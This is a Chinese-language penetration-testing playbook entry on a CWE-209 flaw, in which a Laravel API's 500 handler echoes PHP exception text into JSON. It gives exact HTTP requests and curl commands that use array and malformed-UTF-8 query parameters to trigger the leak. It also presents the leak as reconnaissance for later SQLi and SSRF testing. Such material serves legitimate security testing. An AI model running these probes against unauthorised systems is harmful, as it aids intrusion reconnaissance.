# Laravel 自定义 500 异常处理器把 PHP 异常原文回显进 JSON（CWE-209）

## 一句话
Laravel 自研 API 的异常处理器把 `Throwable->getMessage()` 直接塞进统一 JSON 的 `data` 字段。
把任意字符串型查询参数改成数组，或塞非法 UTF-8，就能让框架内部抛错并读回异常原文——零凭据、只读 GET。

## 前置条件
- Laravel（本例 12）自研 API，统一响应体 `{success,message,data}`
- 500 分支的 handler 把异常 message 放进 data / trace / debug 字段（常见于「自研友好错误 + 方便排查」的写法）
- 无需认证；目标接口存在一个可达的字符串型查询参数

## 触发（实测原样）

### 1) 数组型参数 → PHP 8 "Array to string conversion"
```http
GET /api/v1/alpix/my-tokens/user?wallet_address[]=x HTTP/2
Host: TARGET
User-Agent: <ARTEX_UA>
```
```http
HTTP/2 500
content-type: application/json

{"success":false,"message":"Internal server error","data":"Array to string conversion"}
```

### 2) 非法 UTF-8 → json_encode 失败
```http
GET /api/v1/alpix/my-tokens/user?wallet_address=%FF%FE%00abc HTTP/2
Host: TARGET
```
```http
HTTP/2 500
{"success":false,"message":"Internal server error","data":"Malformed UTF-8 characters, possibly incorrectly encoded"}
```

### 3) 阴性对照：正常参数走业务 404
```http
GET /api/v1/alpix/my-tokens/user?wallet_address=0x1234 HTTP/2
Host: TARGET
```
```http
HTTP/2 404
{"success":false,"message":"User not found with wallet address 0x1234"}
```

### curl 版
```bash
T=https://TARGET
P=/api/v1/alpix/my-tokens/user
curl -s --http1.1 -H "User-Agent: $ARTEX_UA" "$T$P?wallet_address[]=x"        # 500 Array to string conversion
curl -s --http1.1 "$T$P?wallet_address=%FF%FE%00abc"                          # 500 Malformed UTF-8 ...
curl -s --http1.1 "$T$P?wallet_address=0x1234"                                # 404 业务错误（对照）
```

### 同族端点复现（排除单点特例）
`/user-balance?wallet_address[]=x`、`/monthly-tasks?wallet_address[]=x`
→ 均为 500、87 字节、`{"success":false,"message":"Internal server error","data":"Array to string conversion"}` 同结构。

## 判据
四条同时成立才认定：
1. 数组参数 → HTTP 500，`data` 是 PHP 异常原文，而不是固定通用文案；
2. 非法 UTF-8 → 500，`data` 为 `Malformed UTF-8 characters, possibly incorrectly encoded`；
3. 正常参数 → 业务 404/200，说明 500 来自应用异常处理器，不是 WAF/网关伪造页；
4. 至少 2 个端点出现同一现象，排除单点特例。

## 危害边界
- 泄露的是框架/运行时内部错误语义：可判断数组进入了字符串拼接、json_encode 前未做 mb 校验，用于推断参数处理链路/ORM 路径，为后续 SQLi、SSRF 等测试选点。
- 本例未观察到 SQL 语句、文件绝对路径、配置值或环境变量 → 定 low。
- 若 `data`/`trace` 出现 SQL、路径、配置或堆栈 → 直接升 high/critical。

## 失败时的常见原因
- 生产 Laravel 的自定义 handler 只回 `"Server Error"` / `"Internal server error"` 且无 data 字段 → 本路线不成立，转同库 id 516（Laravel APP_DEBUG=false 判否流程）。
- `APP_DEBUG=true` → 变成完整 Ignition/Symfony 错误页（另一条更严重的路线：堆栈、env、源码片段），不在本条范围。
- 参数在 FormRequest/validation 层就被拦（422）→ 数组进不到业务，换参数名或换端点。
- 全局 try/catch 后统一替换 message → 读不到原文。
- 本地代理改写回包 → 用 `--noproxy '*'` 直连复核。